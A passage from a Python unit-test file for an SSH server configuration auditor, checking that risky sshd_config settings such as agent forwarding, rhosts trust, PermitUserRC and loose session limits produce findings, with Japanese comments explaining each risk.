                "AllowTcpForwarding no\n"
                "Match User alice\n"
                "  AllowTcpForwarding remote\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  AllowTcpForwarding all\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("AllowTcpForwarding",
                          findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "AllowTcpForwarding no\n",
                # 最初の no が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "AllowTcpForwarding no\n"
                "AllowTcpForwarding yes\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  AllowTcpForwarding no\n"
                "  AllowTcpForwarding yes\n",
                # Match all の no が後続の条件付き yes を止める
                "PasswordAuthentication no\n"
                "Match all\n"
                "  AllowTcpForwarding no\n"
                "Match User alice\n"
                "  AllowTcpForwarding yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("AllowTcpForwarding",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "AllowTcpForwarding yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("AllowTcpForwarding",
                      findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "AllowTcpForwarding no\n", "windows"), [])

    def test_sshd_allowagentforwarding_yes(self):
        # AllowAgentForwarding 有効だと接続先から手元の
        # ssh-agent へ署名を要求でき、本人の鍵で他の機体へ
        # なりすまして成功しうるため、パスワード認証が
        # 無効でも単独で沈黙しない。既定は yes だが
        # 明示された yes だけを拾う
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "AllowAgentForwarding yes\n",
                "PasswordAuthentication no\n"
                "AllowAgentForwarding no\n"
                "Match User alice\n"
                "  AllowAgentForwarding yes\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  AllowAgentForwarding yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("AllowAgentForwarding",
                          findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "AllowAgentForwarding no\n",
                # 最初の no が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "AllowAgentForwarding no\n"
                "AllowAgentForwarding yes\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  AllowAgentForwarding no\n"
                "  AllowAgentForwarding yes\n",
                # Match all の no が後続の条件付き yes を止める
                "PasswordAuthentication no\n"
                "Match all\n"
                "  AllowAgentForwarding no\n"
                "Match User alice\n"
                "  AllowAgentForwarding yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("AllowAgentForwarding",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "AllowAgentForwarding yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("AllowAgentForwarding",
                      findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "AllowAgentForwarding no\n", "windows"), [])

    def test_sshd_allowstreamlocalforwarding_open(self):
        # AllowStreamLocalForwarding 有効だと SSH で入った
        # 利用者が Unix ドメインソケットへ転送でき、内部
        # サービスへ到達したりさらしたりできるため、
        # パスワード認証が無効でも単独で沈黙しない。
        # 既定は yes だが明示された有効値だけを拾う
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "AllowStreamLocalForwarding yes\n",
                "PasswordAuthentication no\n"
                "AllowStreamLocalForwarding local\n",
                "PasswordAuthentication no\n"
                "AllowStreamLocalForwarding no\n"
                "Match User alice\n"
                "  AllowStreamLocalForwarding remote\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  AllowStreamLocalForwarding all\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("AllowStreamLocalForwarding",
                          findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "AllowStreamLocalForwarding no\n",
                # 最初の no が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "AllowStreamLocalForwarding no\n"
                "AllowStreamLocalForwarding yes\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  AllowStreamLocalForwarding no\n"
                "  AllowStreamLocalForwarding yes\n",
                # Match all の no が後続の条件付き yes を止める
                "PasswordAuthentication no\n"
                "Match all\n"
                "  AllowStreamLocalForwarding no\n"
                "Match User alice\n"
                "  AllowStreamLocalForwarding yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("AllowStreamLocalForwarding",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "AllowStreamLocalForwarding yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("AllowStreamLocalForwarding",
                      findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "AllowStreamLocalForwarding no\n", "windows"), [])

    def test_sshd_ignorerhosts_no(self):
        # IgnoreRhosts が no だと .rhosts・.shosts の信頼
        # 指定が hostbased 認証で使われ、接続元ホストの
        # 信頼だけで成功しうるため、パスワード認証が
        # 無効でも単独で沈黙しない (既定は yes)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "IgnoreRhosts no\n",
                "PasswordAuthentication no\n"
                "IgnoreRhosts yes\n"
                "Match User alice\n"
                "  IgnoreRhosts no\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  IgnoreRhosts no\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("IgnoreRhosts",
                          findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "IgnoreRhosts yes\n",
                # 最初の yes が使われ後続 no は効かない
                "PasswordAuthentication no\n"
                "IgnoreRhosts yes\n"
                "IgnoreRhosts no\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  IgnoreRhosts yes\n"
                "  IgnoreRhosts no\n",
                # Match all の yes が後続の条件付き no を止める
                "PasswordAuthentication no\n"
                "Match all\n"
                "  IgnoreRhosts yes\n"
                "Match User alice\n"
                "  IgnoreRhosts no\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("IgnoreRhosts",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "IgnoreRhosts no\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("IgnoreRhosts",
                      findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "IgnoreRhosts yes\n", "windows"), [])

    def test_sshd_hostbased_packet_name_yes(self):
        # HostbasedUsesNameFromPacketOnly が yes だと
        # hostbased 認証の信頼判定が接続元の申告名だけで
        # 行われ、信頼済みホスト名を名乗るだけで成功しうる
        # ため、パスワード認証が無効でも単独で沈黙しない
        # (既定は no)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "HostbasedUsesNameFromPacketOnly yes\n",
                "PasswordAuthentication no\n"
                "HostbasedUsesNameFromPacketOnly no\n"
                "Match User alice\n"
                "  HostbasedUsesNameFromPacketOnly yes\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  HostbasedUsesNameFromPacketOnly yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("HostbasedUsesNameFromPacketOnly",
                          findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "HostbasedUsesNameFromPacketOnly no\n",
                # 最初の no が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "HostbasedUsesNameFromPacketOnly no\n"
                "HostbasedUsesNameFromPacketOnly yes\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  HostbasedUsesNameFromPacketOnly no\n"
                "  HostbasedUsesNameFromPacketOnly yes\n",
                # Match all の no が後続の条件付き yes を止める
                "PasswordAuthentication no\n"
                "Match all\n"
                "  HostbasedUsesNameFromPacketOnly no\n"
                "Match User alice\n"
                "  HostbasedUsesNameFromPacketOnly yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("HostbasedUsesNameFromPacketOnly",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "HostbasedUsesNameFromPacketOnly yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("HostbasedUsesNameFromPacketOnly",
                      findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "HostbasedUsesNameFromPacketOnly no\n",
            "windows"), [])

    def test_sshd_maxauthtries_high(self):
        # MaxAuthTries が既定の 6 を超えると1接続で多くの
        # 認証試行を許し総当たりを少ない接続で多く試せる
        # ため、パスワード認証が無効でも単独で沈黙しない
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "MaxAuthTries 100\n",
                "PasswordAuthentication no\n"
                "MaxAuthTries 6\n"
                "Match User alice\n"
                "  MaxAuthTries 7\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  MaxAuthTries 100\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("MaxAuthTries", findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "MaxAuthTries 6\n",
                "PasswordAuthentication no\n"
                "MaxAuthTries 3\n",
                # 最初の 6 が使われ後続 100 は効かない
                "PasswordAuthentication no\n"
                "MaxAuthTries 6\n"
                "MaxAuthTries 100\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  MaxAuthTries 6\n"
                "  MaxAuthTries 100\n",
                # Match all の 6 が後続の条件付き 100 を止める
                "PasswordAuthentication no\n"
                "Match all\n"
                "  MaxAuthTries 6\n"
                "Match User alice\n"
                "  MaxAuthTries 100\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("MaxAuthTries",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "MaxAuthTries 100\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("MaxAuthTries", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "MaxAuthTries 6\n",
            "windows"), [])

    def test_sshd_maxstartups_loose(self):
        # MaxStartups が既定 10:30:100 より緩いと未認証接続を
        # 多く抱えられ、正規接続を締め出す足場になるため、
        # パスワード認証が無効でも単独で沈黙しない。
        # Match 配下では使えない指令なので全体設定だけを見る
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "MaxStartups 100:30:1000\n",
                "PasswordAuthentication no\n"
                "MaxStartups 10:30:101\n",
                "PasswordAuthentication no\n"
                "MaxStartups 11:30:100\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("MaxStartups", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "MaxStartups 10:30:100\n",
                "PasswordAuthentication no\n"
                "MaxStartups 5:30:60\n",
                # 最初の厳しい指定が使われ後続は効かない
                "PasswordAuthentication no\n"
                "MaxStartups 10:30:100\n"
                "MaxStartups 100:30:1000\n",
                # Match 配下の値は sshd が受け付けない
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  MaxStartups 100:30:1000\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("MaxStartups",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "MaxStartups 100:30:1000\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("MaxStartups", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "MaxStartups 10:30:100\n", "windows"), [])
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "Match User alice\n"
            "  MaxStartups 100:30:1000\n", "windows"), [])

    def test_sshd_usedns_yes(self):
        # UseDNS yes では逆引き名が信頼判定に使われ、逆引きを
        # 支配する接続元が信頼済みホスト名を名乗って成功し
        # うるため、パスワード認証が無効でも単独で沈黙しない。
        # Match 配下では使えない指令なので全体設定だけを見る
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        findings = check(
            "PasswordAuthentication no\nUseDNS yes\n")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("UseDNS", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\nUseDNS no\n",
                # 最初の no が使われ後続の yes は効かない
                "PasswordAuthentication no\n"
                "UseDNS no\nUseDNS yes\n",
                # Match 配下の値は sshd が受け付けない
                "PasswordAuthentication no\n"
                "Match User alice\n  UseDNS yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("UseDNS",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\nUseDNS yes\n",
            "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("UseDNS", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\nUseDNS no\n",
            "windows"), [])
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "Match User alice\n  UseDNS yes\n",
            "windows"), [])

    def test_sshd_permit_user_rc(self):
        # PermitUserRC yes では ~/.ssh/rc がログインのたびに
        # 実行され、制限付き鍵でも rc 経由で任意のコマンドを
        # 実行できるため、パスワード認証が無効でも単独で
        # 沈黙しない。既定は yes だが明示された yes だけ拾う
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "PermitUserRC yes\n",
                "PasswordAuthentication no\n"
                "PermitUserRC no\n"
                "Match User alice\n"
                "  PermitUserRC yes\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  PermitUserRC yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("PermitUserRC", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "PermitUserRC no\n",
                # 最初の no が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "PermitUserRC no\n"
                "PermitUserRC yes\n",
                # Match all の no が後続 Match を上書きする
                "PasswordAuthentication no\n"
                "Match all\n"
                "  PermitUserRC no\n"
                "Match User alice\n"
                "  PermitUserRC yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("PermitUserRC",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PermitUserRC yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("PermitUserRC", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PermitUserRC no\n", "windows"), [])

    def test_sshd_client_alive_interval_zero(self):
        # ClientAliveInterval 0 では無通信セッションへ生存確認を
        # 送らず放置・乗っ取られたセッションが無期限に残るため、
        # パスワード認証が無効でも単独で沈黙しない。既定も 0
        # だが明示された 0 だけ拾う
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "ClientAliveInterval 0\n",
                "PasswordAuthentication no\n"
                "ClientAliveInterval 300\n"
                "Match User alice\n"
                "  ClientAliveInterval 0s\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  ClientAliveInterval 0\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("ClientAliveInterval",
                          findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "ClientAliveInterval 300\n",
                # 最初の有限値が使われ後続 0 は効かない
                "PasswordAuthentication no\n"
                "ClientAliveInterval 300\n"
                "ClientAliveInterval 0\n",
                # Match all の有限値が後続 Match を上書きする
                "PasswordAuthentication no\n"
                "Match all\n"
                "  ClientAliveInterval 300\n"
                "Match User alice\n"
                "  ClientAliveInterval 0\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("ClientAliveInterval",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "ClientAliveInterval 0\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("ClientAliveInterval", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "ClientAliveInterval 300\n", "windows"), [])

    def test_sshd_tcp_keepalive_yes(self):
        # TCPKeepAlive yes では偽造できる TCP の生存確認に
        # 頼るため、接続が切れた後もセッションが残っている
        # ように見せかけられる。パスワード認証が無効でも
        # 単独で沈黙しない。既定も yes だが明示された
        # yes だけ拾う
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "TCPKeepAlive yes\n",
                "PasswordAuthentication no\n"
                "TCPKeepAlive no\n"
                "Match User alice\n"
                "  TCPKeepAlive yes\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  TCPKeepAlive yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("TCPKeepAlive",
                          findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "TCPKeepAlive no\n",
                # 最初の no が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "TCPKeepAlive no\n"
                "TCPKeepAlive yes\n",
                # Match all の no が後続 Match を上書きする
                "PasswordAuthentication no\n"
                "Match all\n"
                "  TCPKeepAlive no\n"
                "Match User alice\n"
                "  TCPKeepAlive yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("TCPKeepAlive",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "TCPKeepAlive yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("TCPKeepAlive", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "TCPKeepAlive no\n", "windows"), [])

    def test_sshd_max_sessions_high(self):
        # MaxSessions が既定10を超えると1接続で多くの
        # セッションを開けて資源を占有できるため、
        # パスワード認証が無効でも単独で沈黙しない
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "MaxSessions 11\n",
                "PasswordAuthentication no\n"
                "MaxSessions 10\n"
                "Match User alice\n"
                "  MaxSessions 100\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  MaxSessions 11\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("MaxSessions", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "MaxSessions 10\n",
                "PasswordAuthentication no\n"
                "MaxSessions 10\n"
                "MaxSessions 100\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  MaxSessions 10\n"
                "Match User alice\n"
                "  MaxSessions 100\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("MaxSessions",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "MaxSessions 11\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("MaxSessions", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "MaxSessions 10\n", "windows"), [])

    def test_sshd_client_alive_count_max_high(self):
        # ClientAliveCountMax が既定3を超えると無応答の
        # セッションが長く残るため、パスワード認証が
        # 無効でも単独で沈黙しない
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "ClientAliveCountMax 4\n",
                "PasswordAuthentication no\n"
                "ClientAliveCountMax 3\n"
                "Match User alice\n"
                "  ClientAliveCountMax 100\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  ClientAliveCountMax 4\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("ClientAliveCountMax",
                          findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "ClientAliveCountMax 3\n",
                "PasswordAuthentication no\n"
                "ClientAliveCountMax 3\n"
                "ClientAliveCountMax 100\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  ClientAliveCountMax 3\n"
                "Match User alice\n"
                "  ClientAliveCountMax 100\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("ClientAliveCountMax",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "ClientAliveCountMax 4\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("ClientAliveCountMax", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "ClientAliveCountMax 3\n", "windows"), [])

    def test_sshd_print_last_log_no(self):
        # PrintLastLog no だと前回ログインが表示されず不正
        # ログインに気づく手がかりが消えるため、パスワード
        # 認証が無効でも単独で沈黙しない
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "PrintLastLog no\n",
                "PasswordAuthentication no\n"
                "PrintLastLog yes\n"
                "Match User alice\n"
                "  PrintLastLog no\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  PrintLastLog no\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("PrintLastLog", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "PrintLastLog yes\n",
                "PasswordAuthentication no\n"
                "PrintLastLog yes\n"
                "PrintLastLog no\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  PrintLastLog yes\n"
                "Match User alice\n"
                "  PrintLastLog no\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("PrintLastLog",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PrintLastLog no\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("PrintLastLog", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PrintLastLog yes\n", "windows"), [])

    def test_sshd_permit_tty_yes(self):
        # PermitTTY yes だと認証を通った接続が対話端末を
        # 割り当てて対話シェルを使えるため、パスワード認証が
        # 無効でも単独で沈黙しない。既定も yes だが明示された
        # yes だけを拾う
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "PermitTTY yes\n",
                "PasswordAuthentication no\n"
                "PermitTTY no\n"
                "Match User alice\n"
                "  PermitTTY yes\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  PermitTTY yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("PermitTTY", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "PermitTTY no\n",
                "PasswordAuthentication no\n"
                "PermitTTY no\n"
                "PermitTTY yes\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  PermitTTY no\n"
                "Match User alice\n"
                "  PermitTTY yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("PermitTTY",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PermitTTY yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("PermitTTY", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PermitTTY no\n", "windows"), [])

    def test_sshd_streamlocal_bind_mask_loose(self):
        # StreamLocalBindMask が緩いと Unix ソケット転送の
        # ソケットを group/other も使える。既定 0177 (0600) や
        # group/other を全て落とす 0077 では沈黙する
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "StreamLocalBindMask 0000\n",
                "PasswordAuthentication no\n"
                "StreamLocalBindMask 0177\n"
                "Match User alice\n"
                "  StreamLocalBindMask 0117\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  StreamLocalBindMask 0175\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("StreamLocalBindMask",
                          findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "StreamLocalBindMask 0177\n",
                "PasswordAuthentication no\n"
                "StreamLocalBindMask 0077\n",
                "PasswordAuthentication no\n"
                "StreamLocalBindMask 0177\n"
                "StreamLocalBindMask 0000\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  StreamLocalBindMask 0177\n"
                "Match User alice\n"
                "  StreamLocalBindMask 0000\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("StreamLocalBindMask",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "StreamLocalBindMask 0000\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("StreamLocalBindMask", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "StreamLocalBindMask 0177\n", "windows"), [])

    def test_sshd_streamlocal_bind_unlink_yes(self):
        # StreamLocalBindUnlink yes だと転送用ソケットの
        # 既存ファイルを削除して待ち受けを置き換えられ、
        # 他利用者の転送接続を横取りできる。既定は no で、
        # 設定なし・no 先行では沈黙する
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "StreamLocalBindUnlink yes\n",
                "PasswordAuthentication no\n"
                "StreamLocalBindUnlink no\n"
                "Match User alice\n"
                "  StreamLocalBindUnlink yes\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  StreamLocalBindUnlink yes\n"):
            findings = check(config)
